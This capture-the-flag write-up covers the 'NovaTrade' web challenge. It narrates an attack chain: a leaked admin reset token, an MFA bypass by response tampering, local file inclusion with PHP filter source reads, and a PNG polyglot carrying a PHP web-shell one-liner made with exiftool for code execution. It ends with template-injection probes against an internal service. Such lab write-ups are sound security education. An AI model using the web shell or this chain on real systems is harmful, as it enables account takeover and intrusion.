## NovaTrade

## Description
Nothing much, just have fun capturing the flag ahead.

## Exploitation
This one is designed as a crypto investment landing page. You can sign up, log in, and the moment you log in for the first time you’re forced into setting up MFA before you’re allowed anywhere near the actual dashboard.

<img width="1908" height="844" alt="image" src="https://github.com/user-attachments/assets/4edc6ca5-21a7-4393-909f-9bd186484969" />

Once MFA is set up and you’re inside, the dashboard itself doesn’t really have much going on, so the next move was just doing a bit of recon, fuzzing endpoints to see what else exists on the site. A few endpoints turned up that needed admin access, but one stood out, it didn’t need auth at all and leaked the admin’s name, email, and a password reset token.

<img width="1468" height="453" alt="image" src="https://github.com/user-attachments/assets/7c48cc00-13ff-4c09-ab1a-c9fbbaa4bf65" />
<img width="1164" height="465" alt="image" src="https://github.com/user-attachments/assets/d8a8ecab-6281-47e3-b1f5-8aa4fe14dbf1" />

With that reset token in hand, navigating to the admin login page there is reset password option, with the password reset token at hand we can set a brand new password for the admin account directly. Logging in with that new password worked fine, but it immediately it asking for the admin’s own MFA code, and we don't have access to that since isn't our account.

<img width="1791" height="891" alt="image" src="https://github.com/user-attachments/assets/bbe2391d-fea4-477d-a237-a260343c05fe" />
<img width="1844" height="755" alt="image" src="https://github.com/user-attachments/assets/60da175c-bdd7-4159-92de-3449396181c4" />

To figure out a way around that, the move was to go test the exact same MFA flow on my own regular account first, since I actually have a real code there and can watch how the whole thing behaves. Registering a second normal account and stepping through its MFA challenge showed something interesting, once you submit the correct OTP, the response headers include a static MFA token that doesn’t change between accounts or sessions. It’s shared across the whole app rather than being tied to a specific user’s login attempt.

<img width="1478" height="473" alt="image" src="https://github.com/user-attachments/assets/63327aa5-6d1e-490a-afeb-26d14d1a0b1c" />

This tells that we don’t actually need a valid OTP at all, you just need that static token present in the response. So back on the admin side, I submitted a completely wrong MFA code, caught the response, and manipulated it to include that same static token. One extra detail that matters here, every MFA challenge also carries a resume state value string tied to that specific login attempt, and that needs to stay in the response too when you’re doing the manipulation, using another resume state value string breaks the flow entirely, the resume state value string are normally shown in request and same string is also at the response. With both the static token and the resume state included, the server accepted it and dropped us straight into the admin dashboard.

<img width="1491" height="834" alt="image" src="https://github.com/user-attachments/assets/7d4214bd-92a3-4e9f-a760-f3ef36ebd907" />
<img width="1485" height="585" alt="image" src="https://github.com/user-attachments/assets/9b879a78-db0a-4071-8c44-30cc343d5977" />

The only required change is to update the response value to match the success format, ensuring that it includes the constant mfa value and uses the current state value.

<img width="1493" height="576" alt="image" src="https://github.com/user-attachments/assets/159f6699-0d9c-46c6-a55f-0632cf944c0e" />

forwarding the request should land us to the admin dashboard.

<img width="1859" height="622" alt="image" src="https://github.com/user-attachments/assets/1ac6dbd8-92ca-4373-9683-cb44eaa470bf" />

Poking around the admin dashboard, there’s a page parameter in the url that controls what gets loaded, something like `?page=modules/*.php`. That’s a pretty classic shape for local file inclusion, so testing for lfi confirm that the endpoint is vulnerable to lfi.

<img width="1883" height="666" alt="image" src="https://github.com/user-attachments/assets/c1b530bd-5436-4203-b66c-42383febf3c3" />

LFI was confirmed, but trying to read common web source files using the usual default webroot paths like `/var/www/html` came up empty, which was the first sign that this server wasn’t using a standard setup. Since we have LFI already, the logical move was to just read Apache’s own config instead of guessing, so next move is to read `/etc/apache2/sites-enabled/000-default.conf` content through the LFI. The config revealed the actual custom webroot the app was using, and knowing that we can properly point the LFI at the real path and start pulling down the actual PHP source.

<img width="1909" height="564" alt="image" src="https://github.com/user-attachments/assets/dcfc814b-e25d-4d64-9953-0c4254f640be" />

Given that the web root path is already known, we can use PHP filter wrappers to read the contents of admin `dashboard.php` and analyze its implementation to better understand its functionality.

<img width="1895" height="569" alt="image" src="https://github.com/user-attachments/assets/aeb28c24-c130-422a-b8f8-e4f570411610" />

Decoding base64 value gave out how the dashboard works.

```
----SNIP----
$page = $_GET['page'] ?? 'modules/home.php';

$pageTitle = 'Admin · ' . ($navItems[$page] ?? 'Dashboard');
require __DIR__ . '/../includes/header.php';
?>
----SNIP----
include $page;
```

So it’s a straight `include()` on whatever the page parameter holds, no sanitization at all. That normally opens the door to a PHP filter chain attack, where you can encode a payload through a chain of PHP stream filters and get the include to actually execute arbitrary code instead of just reading a file. The problem here though is filter chains tend to generate really long payload strings, and Apache has a setting called `LimitRequestLine` that caps how long a single request line can be. The payload needed for a working filter chain is straight past that limit, so the request just got rejected before it even reached the application.

Although the php filter chain can execute command but when the payload is exceeding it limit trigger the apache `LimitRequestLine`, the next idea was to find another means of RCE. The dashboard has an image upload form, so the plan became uploading a polyglot file, something crafted to be a completely valid image and valid PHP at the same time. The way that works is we take a real image, and stuff actual PHP code into parts of the file that image parsers don’t care about, like a tEXt chunk in a PNG, straight after the image data in a JPG, or hidden inside EXIF metadata. The file still opens fine as an image, still passes checks like `getimagesize()`, and still matches the right magic bytes at the start, so any upload validation looking for `is this really an image` gets satisfied without issue, chaining it with the LFI will lead us to RCE.

```
─$ exiftool -comment='<?php echo `$_GET[1]`; ?>' cat.png
Warning: [minor] Text/EXIF chunk(s) found after PNG IDAT (fixed) - cat.png
    1 image files updated

└─$ exiftool cat.png
ExifTool Version Number         : 12.76
File Name                       : cat.png
Directory                       : .
File Size                       : 139 kB
File Modification Date/Time     : 2026:10:14 06:21:28+01:00
File Access Date/Time           : 2026:10:14 06:21:28+01:00
File Inode Change Date/Time     : 2026:10:14 06:21:28+01:00
File Permissions                : -rw-r--r--
File Type                       : PNG
File Type Extension             : png
MIME Type                       : image/png
Image Width                     : 1920
Image Height                    : 850
Bit Depth                       : 8
Color Type                      : RGB with Alpha
Compression                     : Deflate/Inflate
Filter                          : Adaptive
Interlace                       : Noninterlaced
Exif Byte Order                 : Big-endian (Motorola, MM)
Comment                         : <?php echo `$_GET[1]`; ?>
Image Size                      : 1920x850
Megapixels                      : 1.6
```

By uploading it to the server we can then trigger it using LFI.

<img width="1913" height="593" alt="image" src="https://github.com/user-attachments/assets/c12bbbfd-0d24-4cb7-b7d8-6b7b577aecc4" />

<img width="1211" height="399" alt="image" src="https://github.com/user-attachments/assets/fb4ee77a-63af-40c8-b170-2066310be375" />

Looking around a bit more from that shell, a quick check of local listening ports showed something running on 8080 that wasn’t exposed to the outside at all, only reachable from inside the box itself. Since we already have a working shell through the LFI to polyglot RCE chain, we can setup a proxy or tunnel to reach it or we could just hit it directly with curl from the same shell and see what came back.

```
www-data@0632ed4afd8c:/app$ ss -tulpn
ss -tulpn
Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:PortProcess
tcp   LISTEN 0      128        127.0.0.1:8080       0.0.0.0:*
tcp   LISTEN 0      511          0.0.0.0:3434       0.0.0.0:*
tcp   LISTEN 0      70         127.0.0.1:33060      0.0.0.0:*
tcp   LISTEN 0      151        127.0.0.1:3306       0.0.0.0:*
www-data@0632ed4afd8c:/app$ curl 127.0.0.1:8080
curl 127.0.0.1:8080
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Luminary &mdash; Name Design Studio</title>
<style>
*,*::before,*::after{box-sizing:border-box;margin:0;padding:0}
body{background:#08080f;color:#e8e0d0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",system-ui,sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;position:relative;overflow:hidden}
body::before{content:"";position:fixed;inset:0;background-image:radial-gradient(circle,rgba(201,168,76,.07) 1px,transparent 1px);background-size:30px 30px;pointer-events:none}
```

That came back with a full page, a little `name design studio` thing that takes your name through a GET form and renders it back into the page as part of some personalised design text. Before throwing payloads at it, the smart move is figuring out whether that input is just being printed as plain text or actually being evaluated by a template engine, since those look identical on the surface. The way to tell them apart is sending something that only produces a different output if it’s being evaluated as code. So we can simple SSTI payload `{{ 7*7 }}.

```
www-data@0632ed4afd8c:/app$ curl "127.0.0.1:8080/?name=%7B%7B%207*7%20%7D%7D"
```


<img width="1461" height="702" alt="image" src="https://github.com/user-attachments/assets/21024f95-988a-418c-be6e-376ee2453515" />

If it was just string formatting, we will literally see `{{ 7*7 }}` printed back on the page. Instead it rendered `49`. That means the input isn’t being treated as plain text at all, it’s landing inside a template and getting evaluated, which is the sign of server side template injection.

With SSTI confirmed, the next step was trying to actually get something useful out of it, like reading files or popping a shell through the usual Jinja RCE chains. But throwing a longer payload at it just didn’t work, the response either came back broken or didn’t reflect anything at all, which pointed to some kind of length limit on the input being accepted. So anything long and chained was out, it had to be short and direct.

Given that, I went back to something simple and tried `{{config}}` to dump the application configuration which came back with a flag as part of it conf.

```
www-data@0632ed4afd8c:/app$ curl "127.0.0.1:8080/?name=%7B%7Bconfig%7D%7D"
```


<img width="1455" height="527" alt="image" src="https://github.com/user-attachments/assets/66501024-c36d-410c-95c6-9b7af79e8559" />
